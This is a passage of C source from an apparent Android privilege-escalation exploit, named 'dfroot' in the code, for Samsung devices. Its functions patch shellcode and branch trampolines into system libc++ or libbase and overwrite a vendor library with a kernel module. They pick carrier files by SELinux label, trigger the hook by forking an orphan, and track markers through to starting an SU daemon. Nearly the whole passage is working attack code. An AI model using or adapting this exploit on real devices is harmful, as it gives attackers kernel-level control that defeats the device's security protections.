    uint32_t j2 = (~(i2 ^ s)) & 1u;
    uint16_t hw1 = (uint16_t)(0xf000u | (s << 10) | ((imm >> 11) & 0x3ff));
    uint16_t hw2 = (uint16_t)(0x9000u | (j1 << 13) | (j2 << 11) | (imm & 0x7ff));
    return (uint32_t)hw1 | ((uint32_t)hw2 << 16);
}
#endif

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
#ifdef DFROOT_ARM32
    const size_t tramp_padded = 32;
    (void)first_inst_copy;
#else
    const uint32_t BRANCH = 0x14000000;
    const size_t tramp_padded = 16;
#endif
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    size_t padded; char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) { printf("patch: %s - pad16 alloc failed\n", lib); return -1; }

    if (padded > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%zu)\n", padded);
        free(buf); return -1;
    }

    /* libcxx_arm32.S lives in a read-only .text section. Keep the selected
     * vendor path in writable helper storage and copy it into the temporary
     * shellcode buffer before patching the target library. */
    size_t ko_off = (size_t)libcxx_ko_target_off;
    if (ko_off + sizeof(g_ko_target_path) > padded) {
        printf("shellcode has no room for the vendor target path\n");
        free(buf); return -1;
    }
    memset(buf + ko_off, 0, sizeof(g_ko_target_path));
    memcpy(buf + ko_off, g_ko_target_path, strnlen(g_ko_target_path, sizeof(g_ko_target_path) - 1));

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, padded)) {
        printf("failed to find offsets for %s\n", lib); free(buf); return 1;
    }
    printf("Found: hook=0x%" PRIx64 " shellcode=0x%" PRIx64 " len=%u\n",
           hook_off, shell_off, stage_len);

#ifdef DFROOT_ARM32
    uint32_t hook_insn = thumb_branch_w((int32_t)(shell_off + start_delta - (hook_off + 4)));
    int found_original = 0, found_back = 0;
    for (size_t i = 0; i + sizeof(uint32_t) <= padded; i += 2) {
        uint32_t marker;
        memcpy(&marker, buf + i, sizeof(marker));
        if (marker == 0xdead0001u && !found_original) {
            memcpy(buf + i, &first_insn, sizeof(first_insn));
            found_original = 1;
        } else if (marker == 0xdead0002u && !found_back) {
            uint32_t back_insn = thumb_branch_w((int32_t)((hook_off + 4) -
                                                           (shell_off + i + 4)));
            memcpy(buf + i, &back_insn, sizeof(back_insn));
            found_back = 1;
        }
    }
    if (!found_original || !found_back) {
        printf("ARM32 shellcode placeholders were not found\n");
        free(buf);
        return -1;
    }
#else
    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;
#endif

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); free(buf); return 0;
    }

    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, padded, (off_t)shell_off) == (ssize_t)padded
          && pread(fd, restore->tramp_orig, tramp_padded, (off_t)aligned) == (ssize_t)tramp_padded;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_padded  = (uint32_t)padded;
    restore->tramp_aligned = aligned;
    restore->tramp_padded  = (uint32_t)tramp_padded;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%zu bytes)\n", lib, padded);
    int ret = patch_file_cbc(lib, buf, padded, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    int pos = (int)(hook_off & 15);
    uint8_t blk[32];
    memcpy(blk, restore->tramp_orig, tramp_padded);
    memcpy(&blk[pos], &hook_insn, 4);
    printf("patch: %s <- trampoline (%zu bytes)\n", lib, tramp_padded);
    int ret2 = patch_file_cbc(lib, (char *)blk, tramp_padded, (size_t)aligned, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

/* The file is opened by /vendor/bin/insmod after the shellcode changes its
 * domain to vendor_modprobe.  same_process_hal_file is readable by the
 * linker, but vendor_modprobe is denied that label on recent Samsung builds.
 * Prefer a regular vendor or odm file so the carrier is readable in both
 * stages. */
static int module_source_label(const char *path) {
    char label[256];
    ssize_t n = lgetxattr(path, "security.selinux", label, sizeof(label) - 1);
    if (n <= 0)
        return -1;
    label[n] = '\0';
    if (strstr(label, "vendor_file") || strstr(label, "odm_file"))
        return 1;
    if (strstr(label, "same_process_hal_file") || strstr(label, "system_lib_file"))
        return 0;
    return -1;
}

/*
 * The carrier is temporarily opened as a DT_NEEDED library by the vendor
 * toybox/insmod process on some watches.  Replacing one of those libraries
 * with the aarch64 kernel module makes the 32-bit linker fail before insmod
 * can even parse the module (libcrypto.so is the observed case on L320).
 * Keep these common runtime dependencies out of the generic carrier search.
 */
static int unsafe_insmod_carrier(const char *path) {
    const char *base = strrchr(path, '/');
    base = base ? base + 1 : path;
    static const char *const names[] = {
        "libcrypto.so", "libc.so", "libdl.so", "libm.so", "liblog.so",
        "libbase.so", "libc++.so", "libclang_rt.ubsan_standalone-arm.so"
    };
    for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++)
        if (!strcmp(base, names[i])) return 1;
    return 0;
}

static const char *detect_ko_target(void) {
#ifdef DFROOT_ARM32
    /* libcrypto is a dependency of toybox_vendor/insmod on L320.  If the
     * directory metadata is hidden from the app, falling back to it would
     * make the 32-bit linker reject the carrier before insmod starts. */
    static const char *const fallback = "/vendor/lib/libbinderdebug.so";
    static const char *const candidates[] = {
        "/vendor/lib/libbinderdebug.so",
        "/vendor/lib/libstagefrighthw.so",
        "/vendor/lib/libstagefright_aidl_bufferpool2.so",
        "/vendor/lib/libbinder.so",
        "/vendor/lib/libchrome.so",
        "/vendor/lib/libcrypto.so",
        "/vendor/lib/libcodec2_vndk.so",
        "/odm/lib/libbinderdebug.so",
        "/odm/lib/libstagefrighthw.so",
        "/odm/lib/libstagefright_aidl_bufferpool2.so",
        "/odm/lib/libbinder.so",
        "/odm/lib/libchrome.so",
        "/odm/lib/libcrypto.so",
        "/odm/lib/libcodec2_vndk.so",
    };
#else
    static const char *const fallback = "/vendor/lib64/libbinderdebug.so";
    static const char *const candidates[] = {
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
        "/vendor/lib64/libbinder.so",
        "/vendor/lib64/libchrome.so",
        "/vendor/lib64/libcrypto.so",
        "/vendor/lib64/libcodec2_vndk.so",
        "/odm/lib64/libbinderdebug.so",
        "/odm/lib64/libstagefrighthw.so",
        "/odm/lib64/libstagefright_aidl_bufferpool2.so",
        "/odm/lib64/libbinder.so",
        "/odm/lib64/libchrome.so",
        "/odm/lib64/libcrypto.so",
        "/odm/lib64/libcodec2_vndk.so",
    };
#endif
    /*
     * The module is written at offset zero through the vendor page-cache
     * bridge. The target must be at least as large as the embedded module.
     * Samsung builds ship different sizes for these named libraries, so scan
     * the ABI-specific vendor and odm directories and choose the largest
     * regular .so. This remains independent of a model name and leaves room
     * for future module growth.
     */
    static char best_path[sizeof(g_ko_target_path)];
    const char *best = NULL;
    off_t best_size = -1;
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        struct stat st;
        if (stat(candidates[i], &st) != 0)
            continue;
        if (unsafe_insmod_carrier(candidates[i])) {
            printf("ko_target skip linker dependency: %s\n", candidates[i]);
            continue;
        }
        /* Prefer the stable, known safe order.  Picking the largest .so can
         * select libcrypto, which is loaded by toybox_vendor itself. */
        if (best == NULL && st.st_size > 0) {
            best = candidates[i];
            best_size = st.st_size;
        }
    }
    
#ifdef DFROOT_ARM32
    static const char *const scan_dirs[] = { "/vendor/lib", "/odm/lib" };
#else
    static const char *const scan_dirs[] = { "/vendor/lib64", "/odm/lib64" };
#endif
    for (size_t d = 0; d < sizeof(scan_dirs) / sizeof(scan_dirs[0]); d++) {
        DIR *dir = opendir(scan_dirs[d]);
        if (!dir) continue;
        struct dirent *ent;
        while ((ent = readdir(dir)) != NULL) {
            size_t name_len = strlen(ent->d_name);
            if (name_len < 4 || strcmp(ent->d_name + name_len - 3, ".so"))
                continue;
            char candidate_path[sizeof(best_path)];
            int n = snprintf(candidate_path, sizeof(candidate_path), "%s/%s",
                             scan_dirs[d], ent->d_name);
            if (n <= 0 || (size_t)n >= sizeof(candidate_path)) continue;
            struct stat st;
            if (stat(candidate_path, &st) != 0 || !S_ISREG(st.st_mode)) continue;
            if (module_source_label(candidate_path) <= 0)
                continue;
            if (unsafe_insmod_carrier(candidate_path)) {
                printf("ko_target skip linker dependency: %s\n", candidate_path);
                continue;
            }
            if (best == NULL && st.st_size > 0) {
                memcpy(best_path, candidate_path, (size_t)n + 1);
                best = best_path;
                best_size = st.st_size;
            }
        }
        closedir(dir);
    }
    if (best) {
        int label = module_source_label(best);
        printf("ko_target candidate: %s (%lld bytes, selinux=%s)\n",
               best, (long long)best_size,
               label > 0 ? "vendor_file" : label == 0 ? "incompatible" : "unknown");
        return best;
    }

    /* Some app domains can enumerate neither vendor directories nor stat
     * their entries, even though the crash_dump bridge can read them. Keep a
     * generic Android vendor carrier as the last path. patch_ko() performs an
     * actual bridge read before writing, so a missing path still fails safely
     * with the concrete file operation in the log. */
    printf("ko_target metadata scan unavailable; trying fallback %s\n", fallback);
    return fallback;
}

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len) {
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static void usage(const char *argv0) {
    fprintf(stderr,
            "usage: %s --encap-port N --sender-port N --spi N --aes-key HEX "
            "[--crash-dump PATH] [--libcxx PATH]\n", argv0);
}

static int setup(int argc, char **argv) {
    int encap_port = 0, sender_port = 0;
    uint32_t spi = 0;
    uint8_t aes_key[32];
    int have_aes = 0;
    const char *requested_crash_dump = NULL;
    const char *requested_libcxx = NULL;

    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc)
            encap_port = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc)
            sender_port = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc)
            spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc)
            have_aes = hex_to_bytes(argv[++i], aes_key, sizeof(aes_key)) == 0;
        else if (!strcmp(a, "--crash-dump") && i + 1 < argc)
            requested_crash_dump = argv[++i];
        else if (!strcmp(a, "--libcxx") && i + 1 < argc)
            requested_libcxx = argv[++i];
        else { usage(argv[0]); return 2; }
    }
    if (!encap_port || !sender_port || !spi || !have_aes) {
        usage(argv[0]); return 2;
    }
    if (encap_port < 1 || encap_port > 65535 || sender_port < 1 || sender_port > 65535) {
        fprintf(stderr, "invalid port number\n");
        return 2;
    }

    g_encap_port  = encap_port;
    g_sender_port = sender_port;
    g_spi         = spi;
    g_seq         = 1;
    memcpy(g_aes_key, aes_key, 32);

#ifdef DFROOT_ARM32
    static const char *const crash_dump_paths[] = {
        "/apex/com.android.runtime/bin/crash_dump32",
        "/system/bin/crash_dump32",
        "/system_ext/bin/crash_dump32",
    };
    static const char *const libcxx_paths[] = {
        "/system/lib/libc++.so",
        "/system_ext/lib/libc++.so",
        "/product/lib/libc++.so",
        "/vendor/lib/libc++.so",
        "/odm/lib/libc++.so",
        "/apex/com.android.runtime/lib/bionic/libc++.so",
    };
#else
    static const char *const crash_dump_paths[] = {
        "/apex/com.android.runtime/bin/crash_dump64",
        "/system/bin/crash_dump64",
        "/system_ext/bin/crash_dump64",
    };
    static const char *const libcxx_paths[] = {
        "/system/lib64/libc++.so",
        "/system_ext/lib64/libc++.so",
        "/product/lib64/libc++.so",
        "/vendor/lib64/libc++.so",
        "/odm/lib64/libc++.so",
        "/apex/com.android.runtime/lib64/bionic/libc++.so",
    };
#endif
    static const char *const libbase_paths[] = {
#ifdef DFROOT_ARM32
        "/system/lib/libbase.so",
        "/system_ext/lib/libbase.so",
        "/product/lib/libbase.so",
        "/vendor/lib/libbase.so",
        "/odm/lib/libbase.so",
#else
        "/system/lib64/libbase.so",
        "/system_ext/lib64/libbase.so",
        "/product/lib64/libbase.so",
        "/vendor/lib64/libbase.so",
        "/odm/lib64/libbase.so",
#endif
    };
    g_crash_dump = requested_crash_dump && access(requested_crash_dump, R_OK | X_OK) == 0
        ? requested_crash_dump
        : find_existing(crash_dump_paths,
                        sizeof(crash_dump_paths) / sizeof(crash_dump_paths[0]));
    g_libcxx_path = requested_libcxx && access(requested_libcxx, R_OK) == 0
        ? requested_libcxx
        : find_existing_regular(libcxx_paths,
                                sizeof(libcxx_paths) / sizeof(libcxx_paths[0]));
    g_libbase_path = find_existing_regular(libbase_paths,
                                           sizeof(libbase_paths) / sizeof(libbase_paths[0]));
    if (!g_crash_dump || !g_libcxx_path) {
        printf("runtime paths were not found (crash_dump=%s, libc++=%s)\n",
               g_crash_dump ? g_crash_dump : "missing",
               g_libcxx_path ? g_libcxx_path : "missing");
        return 2;
    }

    const char *ko_target = detect_ko_target();
    if (!ko_target) {
        printf("No vendor target candidate was configured\n");
        return 2;
    }
    strncpy(g_ko_target_path, ko_target, sizeof(g_ko_target_path) - 1);
    g_ko_target_path[sizeof(g_ko_target_path) - 1] = '\0';
    libcxx_ko_target = g_ko_target_path;

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("crash dump: %s\n", g_crash_dump);
    printf("libc++: %s\n", g_libcxx_path);
    if (g_libbase_path) printf("libbase: %s\n", g_libbase_path);
    printf("encap port: %d\n", encap_port);
    printf("spi: 0x%x\n", spi);
    return 0;
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    if (!check_selected_ko_compatibility()) {
        printf("module ABI check failed\n");
        return 1;
    }
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;
    int hook_rc = patch_hook(g_libcxx_path,
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1 && g_libbase_path)
        hook_rc = patch_hook(g_libbase_path,
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(500000);
    
    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
#ifdef DFROOT_ARM32
        { "/dev/dxw",   "shellcode: ARM32 worker started",             -1 },
        { "/dev/dxs",   "shellcode: ARM32 insmod child finished",       -1 },
        { "/dev/dxb0",  "shellcode: insmod exit status bit 0 set",      -1 },
        { "/dev/dxb1",  "shellcode: insmod exit status bit 1 set",      -1 },
        { "/dev/dxb2",  "shellcode: insmod exit status bit 2 set",      -1 },
        { "/dev/dxb3",  "shellcode: insmod exit status bit 3 set",      -1 },
#endif
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading app preferences file",          -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading prefs failed",           1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};

    for (int elapsed = 0; elapsed < 10000; elapsed += 10) {
        usleep(10000);
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (!strcmp(markers[j].path, "/dev/dxs")) {
                    int efd = open("/data/user_de/0/df.root/insmod.stderr", O_RDONLY);
                    if (efd >= 0) {
                        char errbuf[513];
                        ssize_t en = read(efd, errbuf, sizeof(errbuf) - 1);
                        close(efd);
                        if (en > 0) {
                            errbuf[en] = '\0';
                            printf("insmod stderr: %s\n", errbuf);
                        } else {
                            printf("insmod stderr: <empty>\n");
                        }
                    } else {
                        printf("insmod stderr file unavailable (%s)\n", strerror(errno));
                    }
                }
                if (!strcmp(markers[j].path, "/dev/dxb0"))
                    printf("insmod status bit 0 is set; module loading or initialization did not succeed\n");
                if (!strcmp(markers[j].path, "/dev/dxb1"))
                    printf("insmod status bit 1 is set\n");
                if (!strcmp(markers[j].path, "/dev/dxb2"))
                    printf("insmod status bit 2 is set\n");
                if (!strcmp(markers[j].path, "/dev/dxb3"))
                    printf("insmod status bit 3 is set\n");
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    if (seen[6] && !seen[7])
        printf("No dfroot bootstrap marker appeared; failure may be in module loading or early initialization\n");
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setup(argc, argv) != 0) return 2;
    int rc = exploit();
    cleanup();
    return rc;
}
